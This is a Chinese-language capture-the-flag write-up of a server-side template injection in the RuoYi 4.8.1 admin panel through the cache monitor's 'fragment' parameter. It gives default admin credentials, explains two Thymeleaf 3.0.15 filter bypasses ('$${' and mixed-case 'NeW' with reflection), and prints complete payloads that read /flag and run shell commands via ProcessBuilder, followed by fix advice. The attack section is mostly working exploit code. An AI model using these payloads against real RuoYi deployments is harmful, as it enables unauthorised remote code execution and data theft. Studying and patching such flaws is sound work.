# RuoYi 4.8.1 后台 SSTI —— WriteUp

> 目标：以管理员身份登录后，通过 `/monitor/cache/getNames` 的 `fragment` 参数触发
> Thymeleaf 视图名注入（SSTI），读取 `/flag`。

## 0. 环境信息

| 项目 | 值 |
|---|---|
| 应用 | RuoYi 4.8.1（`v4.8.1` 官方 release 源码原样编译，业务代码零改动） |
| 框架 | Spring Boot 2.5.15 / Spring Framework 5.3.39 / Shiro 1.13.0 |
| 模板引擎 | **Thymeleaf 3.0.15.RELEASE**（`thymeleaf-spring5` 3.0.15） |
| 账号 | `admin / admin123` |
| flag 位置 | `/flag`（仅 root 可读，Web 进程以 root 运行） |

版本识别：登录页底部版权、`/` 静态资源里的版本号；或者直接看 jar 内
`BOOT-INF/lib/thymeleaf-3.0.15.RELEASE.jar`。**这一点非常重要**——网上大量复现文章
是按 Thymeleaf 3.0.12 写的，4.8.1 实际是 3.0.15，防护逻辑不一样。

## 1. 登录

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=admin123&rememberMe=false
```

返回 `{"msg":"操作成功","code":0}` 即登录成功，Shiro 会下发 `JSESSIONID`
（服务端会话 + EhCache，不用 Redis）。

## 2. 注入点

`ruoyi-admin/src/main/java/com/ruoyi/web/controller/monitor/CacheController.java`：

```java
@RequiresPermissions("monitor:cache:view")
@PostMapping("/getNames")
public String getCacheNames(String fragment, ModelMap mmap)
{
    mmap.put("cacheNames", cacheService.getCacheNames());
    return prefix + "/cache::" + fragment;      // prefix = "monitor/cache"
}
```

`fragment` 被**原样拼进视图名**，最终视图名是：

```
monitor/cache/cache::<fragment>
```

同一个类里的 `/getKeys`、`/getValue` 也是同样的写法，都能打。

## 3. 为什么能执行代码

Spring MVC 把视图名交给 `ThymeleafViewResolver`，得到 `ThymeleafView`。视图名里
含 `::` 时，`ThymeleafView#renderFragment` 会把 `::` 左边当成模板名、右边当成
fragment 选择器，并且**在解析模板名之前先把它当作 Thymeleaf 表达式求值**
（预处理 `__${...}__`）。

所以只要 fragment 是 `__${SpEL}__::x`，SpEL 就会在服务器上执行。

## 4. Thymeleaf 3.0.15 的两道拦截

### 4.1 `checkViewNameNotInRequest`：视图名/URI/参数里不能出现表达式

`org.thymeleaf.spring5.util.SpringRequestUtils`：

```java
String vn = StringUtils.pack(viewName);
if (!containsExpression(vn)) return;                    // 视图名没有表达式，直接放行
if (containsExpression(pack(request.getRequestURI()))) throw ...;
for (每个请求参数值 pv) {
    if (containsExpression(pv) && vn.contains(pv)) throw ...;   // 参数里有表达式且被拼进了视图名
}
```

第一反应是：参数里有 `${`、视图名里也有 `${`，必被拦。直接发 `__${...}__` 确实被
拦（HTTP 500，日志里是 `View name contains an expression...`）。

**绕过点在 `containsExpression` 本身**：

```java
private static boolean containsExpression(String text) {
    boolean expInit = false;
    for (int i = 0; i < text.length(); i++) {
        char c = text.charAt(i);
        if (!expInit) {
            if (c == '$' || c == '*' || c == '#' || c == '@' || c == '~') expInit = true;
        } else {
            if (c == '{') return true;
            if (!Character.isWhitespace(c)) expInit = false;   // ← 关键
        }
    }
    return false;
}
```

一旦遇到 `$`、`*`、`#`、`@`、`~`，**下一个字符只用来判断"是不是 `{`"，不会再被
当作表达式起始符检查**。于是：

```
$ $ { ... }
↑ ↑
| └─ 被当成"是不是 {"消费掉，且不是 { → expInit 置 false
└─ 作为起始符
```

`$${` 里第二个 `$` 把状态清零，后面的 `{` 就没人管了 —— 函数返回 `false`，
视图名和参数都被判为"没有表达式"，校验直接跳过。

同时 Thymeleaf 的预处理语法允许 `__|...|__` 这种写法（`|` 是字面量替换分隔符，
`$${...}` 求值后会在前面多留一个 `$`，无影响）。这就是公开 POC 里
`__|$${...}|__::.x` 的来历。

### 4.2 `containsSpELInstantiationOrStaticOrParam`：拦 `T(` / `new xxx`

`SPELVariableExpressionEvaluator` 在求值前会检查表达式字符串，命中就直接抛异常：

* `T(`（`T` 后紧跟 `(`）→ 拦
* `T (`（`T` 与 `(` 之间加空格）→ 也拦（3.0.15 补的）
* `new ` + 空白 → 拦

绕过：

* `T(` 干脆不用，改走 **反射**：`#request.getClass().forName(...)...`
* `new` 关键字改成大小写混写 **`NeW`**（检查是小写敏感的），`NeW java.io.File("/flag")` 正常解析

### 4.3 两个坑（实测）

1. **若依的 XssFilter** 会作用在 `/monitor/*` 的 POST 参数上，`EscapeUtil.clean()`
   会把 `<` `>` `&` 转义成 `&lt;` `&gt;` `&#38;`。所以 payload 里不能出现这三个字符，
   命令执行时别用 `>` 重定向，改 `| tee`。
2. **`java.lang.Runtime` / `java.lang.Thread` 的反射链在 3.0.15 上会被拦**
   （`forName` 能过，`getMethod("getRuntime")` 这一步 500）。别在这上面浪费时间，
   直接读文件，或者用 `ProcessBuilder`。

## 5. 读取 flag

思路：不用 `Runtime`，用 `java.nio.file.Files` 反射读文件，再用
`#response.getWriter()` 回显。

```text
fragment=__|$${#response.getWriter().append(NeW java.lang.String(#request.getClass().forName("java.nio.file.Files").getMethod("readAllBytes",#request.getClass().forName("java.nio.file.Path")).invoke(null,NeW java.io.File("/flag").toPath()))).flush()}|__::.x
```

要点：

* `#request.getClass()` 拿到 `Class`，用 `Class.forName` 继续反射（不写 `T(`）；
* `Files.readAllBytes(Path)` 返回 `byte[]`，包一层 `String` 转成文本（`NeW` 绕过关键字）；
* **必须 `.flush()`**：如果只 `print` 不 flush，响应未提交，后续模板不存在的异常
  会让容器把 body 丢掉，只能看到 Spring 默认的 500 JSON；`.flush()` 提交响应后错误页
  就覆盖不了了。

响应体直接就是：

```
flag{xxxxxxxxxxxxxxxx}
```

一键脚本见 `exp.py`：

```bash
python3 exp.py http://target:8080
```

## 6. 命令执行（扩展）

`ProcessBuilder` 没有被拦，可以直接起进程，把输出重定向到文件再读回来：

```text
fragment=__|$${#response.getWriter().append(NeW java.lang.ProcessBuilder("/bin/sh","-c","id").redirectErrorStream(true).redirectOutput(NeW java.io.File("/tmp/.o")).start().waitFor()).flush()}|__::.x
```

然后读 `/tmp/.o`：

```bash
python3 exp.py http://target:8080 --cmd 'id; ls -l /flag'
# uid=0(root) gid=0(root) groups=0(root)
```

## 7. 修复建议

1. 升级 RuoYi 到修复版本（官方提交 `3192899` 之后已对 Thymeleaf 变量做处理）；
2. 不要把用户输入拼进视图名：`fragment` 用白名单枚举，或干脆改成
   `@ResponseBody` 返回 JSON / 用 `th:fragment` 固定选择器；
3. 升级 Thymeleaf（3.0.15 之后 `containsExpression` 的 `$$` 缺陷已被修正，
   3.1.x 也默认禁止在视图名里做表达式预处理）；
4. 纵深防御：Web 进程降权运行，flag 只给 root 读。
